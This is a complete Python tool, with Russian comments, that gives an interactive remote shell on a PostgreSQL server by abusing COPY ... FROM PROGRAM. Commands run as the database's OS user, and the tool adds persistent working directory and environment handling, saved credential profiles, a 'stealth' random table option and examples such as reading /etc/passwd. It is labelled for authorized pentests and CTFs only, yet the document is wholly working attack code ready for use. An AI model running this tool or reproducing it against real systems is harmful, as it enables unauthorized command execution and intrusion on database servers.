#!/usr/bin/env python3
"""
pgexec — полноценный интерактивный «терминал» через PostgreSQL COPY ... FROM PROGRAM.

Запустил один раз — работаешь как в терминале на узле с PostgreSQL, даже если
до узла нет прямого сетевого доступа и reverse-shell не поднять.

    ./pgexec.py corp                 # подключиться по сохранённому профилю и войти в терминал
    ./pgexec.py -H 10.10.10.5 -U postgres -W   # подключиться по параметрам

Команды выполняются на сервере БД от ОС-пользователя PostgreSQL (обычно postgres),
вывод читается обратно по тому же соединению.

Использовать ТОЛЬКО на разрешённых пентестах / CTF.
"""

import argparse
import getpass
import json
import os
import pathlib
import random
import re
import string
import subprocess
import sys

try:
    import readline  # история и редактирование строки
except ImportError:
    readline = None

try:
    import psycopg2
    from psycopg2 import sql
except ImportError:
    sys.exit("[!] Не найден psycopg2. Установите: pip3 install psycopg2-binary")

VERSION = "2.0.0"
DEFAULT_TABLE = "cmd_exec"
APP_DIR = pathlib.Path.home() / ".config" / "pgexec"
CONFIG_FILE = APP_DIR / "config.json"
HISTORY_FILE = APP_DIR / "history"


class C:
    reset = "\x1b[0m"
    red = "\x1b[31m"
    green = "\x1b[32m"
    yellow = "\x1b[33m"
    cyan = "\x1b[36m"
    dim = "\x1b[2m"


USE_COLOR = True


def color(text, code):
    if not USE_COLOR:
        return text
    return code + text + C.reset


def ok(s):
    return color(s, C.green)


def warn(s):
    return color(s, C.yellow)


def err(s):
    return color(s, C.red)


def info(s):
    return color(s, C.cyan)


def dim(s):
    return color(s, C.dim)


# --- профили подключения -----------------------------------------------------
def load_config():
    if not CONFIG_FILE.exists():
        return {"default": None, "profiles": {}}
    try:
        cfg = json.loads(CONFIG_FILE.read_text())
        if "profiles" not in cfg:
            cfg["profiles"] = {}
        return cfg
    except Exception:
        return {"default": None, "profiles": {}}


def save_config(cfg):
    APP_DIR.mkdir(parents=True, exist_ok=True)
    CONFIG_FILE.write_text(json.dumps(cfg, indent=2, ensure_ascii=False))
    try:
        os.chmod(CONFIG_FILE, 0o600)
    except Exception:
        pass


# --- helpers -----------------------------------------------------------------
def random_table():
    return "pg_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))


def shell_quote(s):
    """Заключить строку в одинарные кавычки для sh, экранируя внутренние '."""
    return "'" + s.replace("'", "'\\''") + "'"


def build_command(command, timeout, merge_stderr):
    cmd = command
    if merge_stderr:
        cmd += " 2>&1"
    if timeout and timeout > 0:
        cmd = "timeout %d sh -c %s" % (int(timeout), shell_quote(cmd))
    return cmd


def build_prefix(cwd, env):
    """cd + export перед командой, чтобы эмулировать состояние терминала."""
    parts = []
    if cwd:
        parts.append("cd " + shell_quote(cwd))
    for k, v in env.items():
        parts.append("export %s=%s" % (k, shell_quote(v)))
    if not parts:
        return ""
    return " && ".join(parts) + " && "


# --- подключение -------------------------------------------------------------
def connect(params):
    p = dict(params)
    dsn = p.get("dsn")
    kwargs = {}
    ct = p.get("connect_timeout")
    if ct:
        kwargs["connect_timeout"] = ct
    if p.get("password") is not None:
        kwargs["password"] = p["password"]
    if dsn:
        return psycopg2.connect(dsn, **kwargs)
    for key in ("host", "port", "dbname", "user", "sslmode"):
        v = p.get(key)
        if v is not None:
            kwargs[key] = v
    return psycopg2.connect(**kwargs)


def conn_summary(conn):
    d = conn.get_dsn_parameters()
    user = d.get("user") or "?"
    host = d.get("host") or "?"
    port = d.get("port") or "?"
    db = d.get("dbname") or "?"
    return user, host, port, db


# --- работа с БД -------------------------------------------------------------
def ensure_table(conn, table):
    cur = conn.cursor()
    try:
        cur.execute(sql.SQL("DROP TABLE IF EXISTS {}").format(sql.Identifier(table)))
        cur.execute(
            sql.SQL("CREATE TABLE {} (id serial primary key, output text)").format(
                sql.Identifier(table)
            )
        )
    finally:
        cur.close()


def _exec_copy(conn, table, program_cmd):
    """Выполнить COPY ... FROM PROGRAM и вернуть stdout одной строкой."""
    cur = conn.cursor()
    try:
        cur.execute(
            sql.SQL("COPY {} (output) FROM PROGRAM {}").format(
                sql.Identifier(table), sql.Literal(program_cmd)
            )
        )
        cur.execute(
            sql.SQL("SELECT output FROM {} ORDER BY id").format(sql.Identifier(table))
        )
        rows = cur.fetchall()
    finally:
        cur.close()
    return "\n".join(r[0] for r in rows)


def run_command(conn, table, command, timeout=0, merge_stderr=True):
    cmd = build_command(command, timeout, merge_stderr)
    return _exec_copy(conn, table, cmd)


def change_dir(conn, table, raw_path):
    """cd на сервере; возвращает новый cwd или None при ошибке."""
    if raw_path:
        cmd = "cd %s 2>/dev/null && pwd" % raw_path
    else:
        cmd = "cd 2>/dev/null && pwd"
    out = _exec_copy(conn, table, cmd).strip()
    if not out:
        return None
    return out.splitlines()[-1].strip()


def print_exec_error(e):
    msg = str(e)
    print(err("[-] Ошибка: ") + msg, file=sys.stderr)
    low = msg.lower()
    if "permission denied" in low or "must be superuser" in low or "pg_execute_server_program" in low:
        print(
            warn("[!] Похоже, у роли нет права pg_execute_server_program / суперюзера."),
            file=sys.stderr,
        )
    if "program" in low:
        print(
            dim("[i] COPY ... FROM PROGRAM доступен с PostgreSQL 9.3+; на 11+ нужно право pg_execute_server_program."),
            file=sys.stderr,
        )


# --- баннер / help -----------------------------------------------------------
def banner(conn, table):
    user, host, port, db = conn_summary(conn)
    print(dim("=" * 60))
    print(info("pgexec") + dim(f" v{VERSION} — терминал через PostgreSQL COPY FROM PROGRAM"))
    print(dim("  host: ") + f"{host}:{port}" + dim("  db: ") + f"{db}" + dim("  user: ") + f"{user}")
    print(dim("  table: ") + f"{table}")
    print(dim("  команды выполняются от ОС-пользователя сервера PostgreSQL"))
    print(dim("=" * 60))


def print_help():
    print(
        """
Команды выполняются как в терминале. Встроенные:

  cd [dir]              сменить каталог на удалённом узле (состояние сохраняется)
  pwd                   показать текущий каталог
  export NAME=VALUE     задать переменную окружения для последующих команд
  unset NAME            удалить переменную окружения
  !<cmd>                выполнить команду ЛОКАЛЬНО на своей машине (Kali)
  clear                 очистить экран терминала
  recreate              пересоздать временную таблицу
  reconnect             переподключиться к БД
  timeout <сек>|off     лимит на выполнение (GNU timeout), напр. timeout 30
  table <имя>           сменить имя временной таблицы
  stderr on|off         подмешивать stderr к выводу (по умолчанию on)
  help / ?              эта справка
  exit / quit / \\q     выход

Всё остальное выполняется как команда ОС через COPY ... FROM PROGRAM.

Примеры:
  id; whoami; uname -a
  cd /tmp
  cd /var/log && ls -la
  export TEST=123
  cat /etc/passwd | head -5
  !ls -la
"""
    )


def print_profiles(cfg):
    profiles = cfg.get("profiles", {})
    if not profiles:
        print(dim("[i] Нет сохранённых профилей. Создайте:"))
        print("    ./pgexec.py --save-profile corp -H 10.10.10.5 -U postgres -W")
        return
    default = cfg.get("default")
    for name in sorted(profiles):
        mark = "  " + info("*") if name == default else "  "
        prof = profiles[name]
        if "dsn" in prof:
            desc = prof["dsn"]
        else:
            desc = "%s@%s:%s/%s" % (
                prof.get("user") or "?",
                prof.get("host") or "?",
                prof.get("port") or 5432,
                prof.get("dbname") or "postgres",
            )
        print(f"{mark}{name}: {desc}")


# --- режимы ------------------------------------------------------------------
def resolve_password(params):
    if params.get("password") == "__PROMPT__":
        params["password"] = getpass.getpass("Password: ")
    return params


def run_check(params, table, timeout, stderr_separate):
    try:
        conn = connect(params)
    except psycopg2.Error as e:
        print(err("[-] Не удалось подключиться: ") + str(e), file=sys.stderr)
        return 2

    user, host, port, db = conn_summary(conn)
    print(info("[*] Подключено: ") + f"{user}@{host}:{port}/{db}")
    try:
        ensure_table(conn, table)
        out = run_command(conn, table, "id", timeout, not stderr_separate)
        print(ok("[+] COPY FROM PROGRAM работает, вывод команды 'id':"))
        print(out or dim("(пустой вывод)"))
        return 0
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1
    finally:
        try:
            conn.close()
        except Exception:
            pass


def run_one_shot(params, table, command, timeout, stderr_separate):
    conn = connect(params)
    try:
        ensure_table(conn, table)
        out = run_command(conn, table, command, timeout, not stderr_separate)
        if out:
            print(out)
        else:
            print(dim("[+] (пустой вывод)"))
        return 0
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1
    finally:
        conn.close()


def run_interactive(params, table, timeout, stderr_separate, no_banner):
    conn = connect(params)
    user, host, port, db = conn_summary(conn)

    cwd = None
    env = {}
    merge_stderr = not stderr_separate

    if not no_banner:
        banner(conn, table)
    ensure_table(conn, table)

    # стартовый каталог — домашний каталог пользователя postgres
    try:
        cwd = change_dir(conn, table, "")
    except psycopg2.Error:
        cwd = None

    # история команд
    try:
        if readline:
            APP_DIR.mkdir(parents=True, exist_ok=True)
            readline.read_history_file(str(HISTORY_FILE))
            readline.set_history_length(1000)
    except Exception:
        pass

    while True:
        path = cwd or "?"
        prompt = color(f"{user}@{host}:{path}$ ", C.cyan)
        try:
            line = input(prompt)
        except EOFError:
            print()
            break
        except KeyboardInterrupt:
            print()
            continue

        line = line.strip()
        if not line:
            continue

        parts = line.split(None, 1)
        verb = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        if verb in ("exit", "quit", "\\q"):
            break
        if verb in ("help", "?"):
            print_help()
            continue
        if verb == "clear":
            os.system("clear" if os.name != "nt" else "cls")
            continue
        if verb == "recreate":
            try:
                ensure_table(conn, table)
                print(ok(f"[+] таблица {table} пересоздана"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "reconnect":
            try:
                conn.close()
            except Exception:
                pass
            try:
                conn = connect(params)
                ensure_table(conn, table)
                print(ok("[+] подключение пересоздано"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "timeout":
            if arg.strip().lower() in ("", "off", "0"):
                timeout = 0
                print(info("[i] timeout выключен"))
            else:
                try:
                    timeout = int(arg)
                    print(info(f"[i] timeout = {timeout}с"))
                except ValueError:
                    print(err("[-] timeout <сек>|off"))
            continue
        if verb == "table":
            if arg.strip():
                table = arg.strip()
            try:
                ensure_table(conn, table)
                print(ok(f"[+] используется таблица {table}"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "stderr":
            v = arg.strip().lower()
            if v in ("on", "1", "yes"):
                merge_stderr = True
            elif v in ("off", "0", "no"):
                merge_stderr = False
            else:
                print(err("[-] stderr on|off"))
                continue
            print(info(f"[i] stderr -> stdout: {merge_stderr}"))
            continue

        # cd — поддержка смены каталога с сохранением состояния
        if verb == "cd":
            target = arg.strip()
            if not target:
                new = change_dir(conn, table, "")
                if new is None:
                    print(err("[-] cd: не удалось сменить каталог"))
                else:
                    cwd = new
                continue

            if "&&" in target:
                left, _, right = target.partition("&&")
                new = change_dir(conn, table, left.strip())
                if new is None:
                    print(err(f"[-] cd: нет такого каталога: {left.strip()}"))
                    continue
                cwd = new
                try:
                    out = run_command(
                        conn, table,
                        build_prefix(cwd, env) + right.strip(),
                        timeout, merge_stderr,
                    )
                except psycopg2.Error as e:
                    print_exec_error(e)
                    continue
                print(out or dim("(пустой вывод)"))
                continue

            new = change_dir(conn, table, target)
            if new is None:
                print(err(f"[-] cd: нет такого каталога: {target}"))
            else:
                cwd = new
            continue

        if verb == "pwd":
            print(cwd or dim("(неизвестно)"))
            continue

        if verb == "export":
            expr = arg.strip()
            if not expr:
                if env:
                    print("\n".join("%s=%s" % (k, v) for k, v in env.items()))
                else:
                    print(dim("(переменные окружения не заданы)"))
                continue
            if "=" in expr:
                name, _, value = expr.partition("=")
                name = name.strip()
                if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", name):
                    print(err("[-] export: некорректное имя переменной"))
                    continue
                env[name] = value.strip().strip("'\"")
                print(info(f"[i] export {name}"))
            else:
                name = expr.strip()
                if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", name):
                    print(err("[-] export: некорректное имя переменной"))
                    continue
                env[name] = ""
                print(info(f"[i] export {name}"))
            continue

        if verb == "unset":
            name = arg.strip()
            if name in env:
                env.pop(name)
                print(info(f"[i] unset {name}"))
            continue

        # локальная команда на своей машине
        if verb.startswith("!"):
            local_cmd = line[1:].strip()
            if not local_cmd:
                print(dim("[i] !<cmd> — выполнить команду локально (на Kali)"))
                continue
            subprocess.run(local_cmd, shell=True)
            continue

        # обычная команда на удалённом узле
        try:
            out = run_command(
                conn, table,
                build_prefix(cwd, env) + line,
                timeout, merge_stderr,
            )
        except psycopg2.Error as e:
            print_exec_error(e)
            continue

        if out:
            print(out)
        else:
            print(dim("(пустой вывод)"))

    try:
        if readline:
            readline.write_history_file(str(HISTORY_FILE))
    except Exception:
        pass

    conn.close()
    return 0


# --- main --------------------------------------------------------------------
def main():
    global USE_COLOR

    p = argparse.ArgumentParser(
        description="Терминал через PostgreSQL COPY FROM PROGRAM (authorized pentest only)",
        epilog="Примеры:\n"
        "  %(prog)s corp                            # подключиться по профилю\n"
        "  %(prog)s 'postgresql://u:p@10.10.10.5:5432/postgres'\n"
        "  %(prog)s -H 10.10.10.5 -U postgres -W     # интерактивный терминал\n"
        "  %(prog)s corp -c 'id; uname -a'           # одна команда по профилю\n"
        "  %(prog)s --save-profile corp -H 10.10.10.5 -U postgres -W\n"
        "  %(prog)s --list-profiles\n",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("target", nargs="?", help="имя профиля или DSN (postgresql://user:pass@host:port/db)")
    p.add_argument("-H", "--host", default=None, help="хост PostgreSQL")
    p.add_argument("-p", "--port", type=int, default=None, help="порт (по умолчанию 5432)")
    p.add_argument("-U", "--user", default=None, help="пользователь БД")
    p.add_argument("-W", "--password", nargs="?", const="__PROMPT__", default=None,
                   help="пароль; без значения — спросить интерактивно (можно через PGPASSWORD/.pgpass)")
    p.add_argument("-d", "--dbname", default=None, help="имя БД (по умолчанию postgres)")
    p.add_argument("--sslmode", default=None, help="sslmode (по умолчанию prefer)")
    p.add_argument("--connect-timeout", type=int, default=10, help="таймаут подключения, сек (по умолчанию 10)")
    p.add_argument("-c", "--command", help="выполнить одну команду и выйти")
    p.add_argument("-t", "--table", default=DEFAULT_TABLE, help="имя временной таблицы (по умолчанию cmd_exec)")
    p.add_argument("--random-table", action="store_true", help="случайное имя временной таблицы (стелс)")
    p.add_argument("--timeout", type=int, default=0, help="обернуть команду в GNU timeout <сек>")
    p.add_argument("--stderr-separate", action="store_true", help="не подмешивать stderr к stdout")
    p.add_argument("--check", action="store_true", help="проверить подключение и право, затем выйти")
    p.add_argument("--no-banner", action="store_true", help="не печатать баннер")
    p.add_argument("--no-color", action="store_true", help="отключить цвета")
    p.add_argument("--save-profile", nargs="?", const="default", metavar="NAME",
                   help="сохранить параметры подключения в профиль (по умолчанию 'default')")
    p.add_argument("--delete-profile", metavar="NAME", help="удалить профиль")
    p.add_argument("--set-default", metavar="NAME", help="сделать профиль используемым по умолчанию")
    p.add_argument("--list-profiles", action="store_true", help="показать сохранённые профили")
    args = p.parse_args()

    USE_COLOR = not args.no_color
    cfg = load_config()

    # один позиционный аргумент: либо имя профиля, либо DSN
    dsn = None
    profile_name = None
    if args.target:
        if "://" in args.target:
            dsn = args.target
        else:
            profile_name = args.target

    if args.list_profiles:
        print_profiles(cfg)
        return 0

    if args.set_default:
        name = args.set_default
        if name in cfg.get("profiles", {}):
            cfg["default"] = name
            save_config(cfg)
            print(ok(f"[+] профиль '{name}' теперь используется по умолчанию"))
        else:
            print(err(f"[-] профиль '{name}' не найден"))
        return 0

    if args.delete_profile:
        name = args.delete_profile
        if name in cfg.get("profiles", {}):
            del cfg["profiles"][name]
            if cfg.get("default") == name:
                cfg["default"] = None
            save_config(cfg)
            print(ok(f"[+] профиль {name} удалён"))
        else:
            print(err(f"[-] профиль {name} не найден"))
        return 0

    if args.save_profile is not None:
        name = args.save_profile
        if dsn:
            prof = {"dsn": dsn}
        else:
            prof = {
                "host": args.host,
                "port": args.port if args.port is not None else 5432,
                "user": args.user,
                "dbname": args.dbname if args.dbname is not None else "postgres",
                "sslmode": args.sslmode if args.sslmode is not None else "prefer",
            }
        if args.password == "__PROMPT__":
            prof["password"] = getpass.getpass("Password: ")
        elif args.password is not None:
            prof["password"] = args.password
        else:
            prof["password"] = None

        cfg.setdefault("profiles", {})[name] = prof
        if name == "default":
            cfg["default"] = "default"
        save_config(cfg)
        print(ok(f"[+] профиль '{name}' сохранён в {CONFIG_FILE} (chmod 600)"))
        if prof.get("password"):
            print(warn("[!] Пароль сохранён в открытом виде; файл доступен только вам (0600)."))
        return 0

    # определяем параметры подключения
    params = None

    if profile_name:
        prof = cfg.get("profiles", {}).get(profile_name)
        if not prof:
            print(err(f"[-] профиль '{profile_name}' не найден. Доступно: {', '.join(sorted(cfg.get('profiles', {}))) or 'нет'}"))
            return 2
        params = dict(prof)
    elif not dsn and not args.host:
        default_name = cfg.get("default")
        if default_name:
            prof = cfg.get("profiles", {}).get(default_name)
            if prof:
                params = dict(prof)
                print(dim(f"[i] использую профиль по умолчанию: {default_name}"))

    if params is None:
        if dsn:
            params = {"dsn": dsn}
        else:
            params = {
                "host": args.host if args.host is not None else os.environ.get("PGHOST", "127.0.0.1"),
                "port": args.port if args.port is not None else 5432,
                "user": args.user,
                "dbname": args.dbname if args.dbname is not None else "postgres",
                "sslmode": args.sslmode if args.sslmode is not None else "prefer",
            }
        params["connect_timeout"] = args.connect_timeout
        params["password"] = args.password
    else:
        # из профиля; таймаут/пароль из CLI приоритетнее, если заданы явно
        if args.password is not None:
            params["password"] = args.password
        params["connect_timeout"] = args.connect_timeout

    params = resolve_password(params)

    if args.random_table:
        args.table = random_table()

    try:
        if args.check:
            return run_check(params, args.table, args.timeout, args.stderr_separate)
        if args.command:
            return run_one_shot(params, args.table, args.command, args.timeout, args.stderr_separate)
        return run_interactive(params, args.table, args.timeout, args.stderr_separate, args.no_banner)
    except psycopg2.OperationalError as e:
        print(err("[-] Ошибка подключения: ") + str(e), file=sys.stderr)
        return 2
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1


if __name__ == "__main__":
    sys.exit(main())
